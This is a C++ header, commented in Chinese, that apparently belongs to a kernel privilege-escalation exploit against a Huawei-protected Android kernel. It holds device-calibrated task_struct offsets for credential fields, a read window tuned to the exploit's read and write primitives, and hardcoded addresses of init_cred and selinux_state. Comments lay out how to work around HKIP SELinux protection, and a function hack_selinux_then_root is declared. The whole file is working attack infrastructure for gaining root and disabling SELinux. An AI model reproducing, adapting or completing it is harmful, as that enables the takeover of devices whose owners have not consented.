#pragma once
#include <atomic>
#include "../const.h"
// task_struct 偏移（以本文件下面的常量为准：cred=0x9c0、comm=0x9d0、tasks=0x6c0，均为本机实测校正）。
constexpr unsigned long OFF_TASKS      = 0x6c0;  // struct list_head tasks（实机验证：0x6c0 的 list 静态自指、运行后 populated；0x6d8 一直自指）
constexpr unsigned long OFF_CHILDREN   = 0x800;  // struct list_head children
constexpr unsigned long OFF_SIBLING    = 0x810;  // child->sibling − 本值 = child task
constexpr unsigned long OFF_REAL_CRED  = 0x9b8;  // const struct cred *real_cred
constexpr unsigned long OFF_CRED       = 0x9c0;  // const struct cred *cred
constexpr unsigned long OFF_COMM       = 0x9d0;  // char comm[16]

// 单次读窗口：从 sched_info.pcount（0x6b8）读到 comm 首 8 字节（0x9d0），一次读拿全
// tasks.prev / children.next / real_cred / cred / comm。
// 为什么从 pcount 起读：读原语的寄生写落在读目标的首 8 字节；pcount 只是调度统计值，
// 先被踩成内核指针、紧接着用 2 号布局写回 0，对内核无功能影响（DBY 原版也是这个套路）。
constexpr unsigned long OFF_READ_BASE = 0x6b8;  // sched_info.pcount
constexpr int IDX_TASKS_PREV = (OFF_TASKS + 8 - OFF_READ_BASE) / 8; // 2 (=0x6c8)
constexpr int IDX_REAL_CRED  = (OFF_REAL_CRED - OFF_READ_BASE) / 8; // 96
constexpr int IDX_CRED       = (OFF_CRED - OFF_READ_BASE) / 8;      // 97
constexpr int IDX_COMM       = (OFF_COMM - OFF_READ_BASE) / 8;      // 99
constexpr int READ_QWORDS    = IDX_COMM + 1;                        // 100
static_assert(OFF_READ_BASE + READ_QWORDS * 8 == OFF_COMM + 8, "读窗口必须以 comm 首 8 字节结尾");
inline unsigned long LINK_INIT_CRED = 0xffffffc0133a7c18UL; // 靶场 out/System.map：init_cred；真机见 real_addr()
constexpr char PARENT_COMM[16] = "glroot!!";
constexpr unsigned long PARENT_COMM_HEAD = 0x2121746f6f726c67; // "glroot!!" 前 8 字节（小端）
constexpr int MAX_HOPS = 5; // 槽预算：1 + 2*5 + 1 + 2 = 14 发

// 靶场 selinux_state（out/vmlinux nm）。注意靶场和真机都开了 CONFIG_HKIP_SELINUX_PROT：
// +0 是 checkreqprot 之类的标志，不是 initialized；+8 才是 struct selinux_prot *prot，
// initialized 在 prot 指向的 prmem RO_NO_RECL 池里（HHEE/只读，写原语写不到）。
// 所以 DBY 的「写 state+2 = initialized」在 5.10 上无效；移植 SELinux 流程时要改成操作
// state->prot（+8，在 .bss 可写），详见后续计划。
inline unsigned long LINK_SELINUX_STATE = 0xffffffc013731c68UL;
void hack_selinux_then_root();

// 0 号 CPU idle 的 16KB 内核栈底
// 热换 policy 的副本就放在 +0x100：栈从高地址往下长，栈底这 0x700 字节没人用。
inline unsigned long LINK_INIT_THREAD_UNION = 0xffffffc012f64000;
